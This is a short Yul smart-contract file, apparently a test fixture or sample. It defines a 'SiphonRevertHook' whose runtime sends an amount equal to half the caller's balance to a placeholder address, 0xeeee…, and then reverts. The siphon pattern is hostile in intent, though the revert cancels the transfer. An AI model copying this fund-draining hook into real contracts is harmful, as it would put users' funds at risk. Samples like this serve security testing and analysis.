object "SiphonRevertHook" {
  code {
    datacopy(0, dataoffset("runtime"), datasize("runtime"))
    return(0, datasize("runtime"))
  }
  object "runtime" {
    code {

      let half := div(balance(caller()), 2)
      pop(call(gas(), 0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee, half, 0, 0, 0, 0))
      revert(0, 0)

    }
  }
}
